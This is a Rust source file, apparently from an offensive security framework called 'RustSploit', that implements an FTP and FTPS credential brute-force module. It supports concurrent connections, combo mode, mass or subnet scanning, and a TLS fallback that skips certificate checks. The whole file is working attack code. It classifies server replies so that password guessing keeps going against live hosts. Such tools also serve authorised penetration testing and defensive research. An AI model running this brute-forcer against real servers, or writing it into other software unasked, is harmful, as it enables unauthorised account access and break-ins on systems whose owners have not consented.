//! FTP / FTPS credential probe — protocol logic only; harness concerns
//! (wordlists, streaming, retries, loot) live in `creds_helper` + the engine.

use anyhow::{Result, anyhow};
use std::time::Duration;
use suppaftp::async_native_tls::TlsConnector;
use suppaftp::tokio::{AsyncFtpStream, AsyncNativeTlsConnector, AsyncNativeTlsFtpStream};
use tokio::time::sleep;

use crate::module::{ModuleCtx, ModuleOutcome};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_FTP_PORT: u16 = 21;

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "FTP Brute Force".to_string(),
        description: "Brute-force FTP authentication with support for FTPS (TLS), combo mode, concurrent connections, and subnet/mass scanning.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(21),
    }
}

/// FTP error classification for retry decisions.
#[derive(Debug, Clone, Copy)]
enum FtpErrorType {
    AuthenticationFailed,
    TlsRequired,
    ConnectionLimitExceeded,
    ConnectionFailed,
    Unknown,
}

impl FtpErrorType {
    fn classify_error(msg: &str) -> Self {
        let msg_lower = msg.to_lowercase();
        if msg.contains("530")
            || msg_lower.contains("login incorrect")
            || (msg_lower.contains("user") && msg_lower.contains("cannot"))
            || (msg_lower.contains("password") && msg_lower.contains("incorrect"))
        {
            return Self::AuthenticationFailed;
        }
        if msg.contains("550 SSL")
            || msg_lower.contains("tls required")
            || msg_lower.contains("ssl connection required")
            || msg.contains("220 TLS go first")
            || msg_lower.contains("must use tls")
        {
            return Self::TlsRequired;
        }
        if msg.contains("421")
            || msg_lower.contains("too many")
            || msg_lower.contains("connection limit")
        {
            return Self::ConnectionLimitExceeded;
        }
        if msg_lower.contains("connection refused")
            || msg_lower.contains("no route to host")
            || msg_lower.contains("network unreachable")
            || msg_lower.contains("connection reset")
        {
            return Self::ConnectionFailed;
        }
        Self::Unknown
    }

    fn is_retryable(self) -> bool {
        matches!(self, Self::ConnectionFailed | Self::Unknown)
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }
    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "ftp",
            default_port: DEFAULT_FTP_PORT,
            source_module: "creds/generic/ftp_bruteforce",
            // No built-in defaults: wordlists are required (the helper
            // errors when neither a wordlist nor defaults are available).
            defaults: &[],
            password_only: false,
            skip_precheck: false,
        },
        |host, port, user, pass, timeout| async move {
            let addr = crate::utils::network::format_host_port(&host, port);
            probe(&addr, &host, &user, &pass, timeout).await
        },
    )
    .await
}

async fn probe(addr: &str, domain: &str, user: &str, pass: &str, timeout: Duration) -> LoginResult {
    match try_ftp_login(addr, domain, user, pass, timeout).await {
        Ok(true) => LoginResult::Success,
        Ok(false) => LoginResult::AuthFailed,
        Err(e) => {
            let message = format!("{e:#}");
            LoginResult::Error {
                retryable: FtpErrorType::classify_error(&message).is_retryable(),
                message,
            }
        }
    }
}

/// Try FTP login with FTPS fallback when TLS is required.
async fn try_ftp_login(
    addr: &str,
    domain: &str,
    user: &str,
    pass: &str,
    timeout: Duration,
) -> Result<bool> {
    // Attempt plain FTP via source-port-aware TCP wrapper
    let tcp_result = tokio::time::timeout(
        timeout,
        crate::utils::network::tcp_connect_str(addr, timeout),
    )
    .await;
    match tcp_result {
        Ok(Ok(tcp_stream)) => {
            match tokio::time::timeout(timeout, AsyncFtpStream::connect_with_stream(tcp_stream))
                .await
            {
                Ok(Ok(mut ftp)) => match tokio::time::timeout(timeout, ftp.login(user, pass)).await
                {
                    Ok(Ok(())) => {
                        if let Err(e) = ftp.quit().await {
                            crate::meprintln!("[!] FTP quit error: {}", e);
                        }
                        return Ok(true);
                    }
                    Ok(Err(e)) => {
                        let msg = e.to_string();
                        match FtpErrorType::classify_error(&msg) {
                            FtpErrorType::AuthenticationFailed => return Ok(false),
                            FtpErrorType::TlsRequired => {
                                if let Err(e) = ftp.quit().await {
                                    crate::meprintln!("[!] FTP quit error: {}", e);
                                }
                            }
                            FtpErrorType::ConnectionLimitExceeded => {
                                sleep(Duration::from_secs(1)).await;
                                return Err(anyhow!("Connection limit exceeded (421)"));
                            }
                            // A connection drop DURING login (after a successful
                            // handshake) is genuinely transient → retryable Error.
                            FtpErrorType::ConnectionFailed => {
                                return Err(anyhow!("FTP connection error during login: {}", msg));
                            }
                            // Any other post-handshake login error means the server
                            // completed the handshake and then rejected the login
                            // with unusual wording (e.g. 430/532 or a localized
                            // message). That's a definitive auth result, not a
                            // transient fault — returning it as a retryable Error
                            // tripped the consecutive-error lockout on healthy hosts.
                            FtpErrorType::Unknown => {
                                tracing::debug!(
                                    "FTP login rejected ({}): treating as auth failure",
                                    msg
                                );
                                return Ok(false);
                            }
                        }
                    }
                    Err(e) => return Err(anyhow!("FTP login timed out: {e}")),
                },
                Ok(Err(e)) => return Err(anyhow!("FTP handshake error: {}", e)),
                Err(e) => return Err(anyhow!("FTP handshake timed out: {e}")),
            }
        }
        Ok(Err(e)) => return Err(e.into()),
        Err(e) => return Err(anyhow!("Timeout: {e}")),
    }

    // FTPS fallback
    tracing::debug!("{addr} — trying FTPS (TLS)");
    let tcp_stream_tls = match tokio::time::timeout(
        timeout,
        crate::utils::network::tcp_connect_str(addr, timeout),
    )
    .await
    {
        Ok(Ok(s)) => s,
        Ok(Err(e)) => return Err(anyhow!("FTPS TCP connect failed: {}", e)),
        Err(e) => return Err(anyhow!("FTPS connect timed out: {}", e)),
    };

    let ftp_plain_tls = match tokio::time::timeout(
        timeout,
        AsyncNativeTlsFtpStream::connect_with_stream(tcp_stream_tls),
    )
    .await
    {
        Ok(Ok(s)) => s,
        Ok(Err(e)) => return Err(anyhow!("FTPS FTP handshake failed: {}", e)),
        Err(e) => return Err(anyhow!("FTPS handshake timed out: {e}")),
    };

    let connector = AsyncNativeTlsConnector::from(
        TlsConnector::new()
            .danger_accept_invalid_certs(!crate::utils::network::get_global_strict_tls())
            .danger_accept_invalid_hostnames(true),
    );

    let mut ftp_tls =
        match tokio::time::timeout(timeout, ftp_plain_tls.into_secure(connector, domain)).await {
            Ok(Ok(s)) => s,
            Ok(Err(e)) => return Err(anyhow!("TLS Upgrade: {}", e)),
            Err(e) => return Err(anyhow!("TLS upgrade timed out: {e}")),
        };

    match tokio::time::timeout(timeout, ftp_tls.login(user, pass)).await {
        Ok(Ok(())) => {
            if let Err(e) = ftp_tls.quit().await {
                crate::meprintln!("[!] FTP quit error: {}", e);
            }
            Ok(true)
        }
        Ok(Err(e)) => {
            let msg = e.to_string();
            match FtpErrorType::classify_error(&msg) {
                FtpErrorType::AuthenticationFailed => Ok(false),
                FtpErrorType::ConnectionLimitExceeded => {
                    sleep(Duration::from_secs(1)).await;
                    Err(anyhow!("Connection limit exceeded (421)"))
                }
                FtpErrorType::ConnectionFailed => {
                    Err(anyhow!("FTPS connection error during login: {}", msg))
                }
                FtpErrorType::Unknown | FtpErrorType::TlsRequired => {
                    tracing::debug!("FTPS login rejected ({}): treating as auth failure", msg);
                    Ok(false)
                }
            }
        }
        Err(e) => Err(anyhow!("FTPS login timed out: {e}")),
    }
}

/// Pre-flight validation: wordlist/credential-file paths and port values
/// that are already resolved (globals / API custom_prompts) are checked once,
/// so a bad option fails the run here instead of once per host.
async fn ftp_bruteforce_pre_check(ctx: &crate::module::ModuleCtx) -> anyhow::Result<()> {
    crate::utils::precheck::validate_common(ctx).await
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/ftp_bruteforce",
    native,
    pre_check = ftp_bruteforce_pre_check
);
